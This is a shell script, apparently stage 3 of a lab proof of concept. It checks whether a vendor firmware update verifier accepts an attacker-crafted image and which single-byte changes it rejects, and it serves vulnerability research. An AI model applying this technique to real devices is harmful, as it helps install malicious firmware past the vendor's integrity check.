#!/bin/sh
# B13-29 PoC stage 3 (guest booted from the ATTACKER-CRAFTED image).  The vendor binaries in that
# image are unmodified; which single-byte changes does the vendor verifier reject?
B=/lab/busybox
echo "=== B13POC3 begin ==="
echo "[bin] sha256 of vendor update-chain binaries inside the crafted image:"
$B sha256sum /bin/checkupfile /bin/update_main /bin/boa /web/cgi-bin/cgitest.cgi
echo "[PoC] vendor /tmp/checkupfile 0 10350416 on the ATTACKER-CRAFTED image (this running system)"
$B cp /lab/evil.bin /tmp/upload_file
/tmp/checkupfile 0 10350416
echo "[PoC] checkupfile rc=$?"
echo "[neg3] one byte flipped in the rootfs payload (image offset 0x17fc62)"
$B dd if=/lab/patch_17fc62.bin of=/tmp/upload_file bs=1 seek=1540194 conv=notrunc 2>/dev/null
echo "[neg3] bytes differing from evil.bin: `$B cmp -l /lab/evil.bin /tmp/upload_file | $B wc -l`"
/tmp/checkupfile 0 10350416
echo "[neg3] checkupfile rc=$?"
echo "[neg2] one byte flipped at the start of the rootfs payload (image offset 0x15fc62)"
$B cp /lab/evil.bin /tmp/upload_file
$B dd if=/lab/patch_15fc62.bin of=/tmp/upload_file bs=1 seek=1440866 conv=notrunc 2>/dev/null
echo "[neg2] bytes differing from evil.bin: `$B cmp -l /lab/evil.bin /tmp/upload_file | $B wc -l`"
/tmp/checkupfile 0 10350416
echo "[neg2] checkupfile rc=$?"
echo "[neg1] one byte flipped inside the kernel payload (image offset 0x2918)"
$B cp /lab/evil.bin /tmp/upload_file
$B dd if=/lab/patch_2918.bin of=/tmp/upload_file bs=1 seek=10520 conv=notrunc 2>/dev/null
echo "[neg1] bytes differing from evil.bin: `$B cmp -l /lab/evil.bin /tmp/upload_file | $B wc -l`"
/tmp/checkupfile 0 10350416
echo "[neg1] checkupfile rc=$?"
echo "[upstatus] `$B cat /tmp/upstatus 2>/dev/null`"
echo "=== B13POC3 done ==="
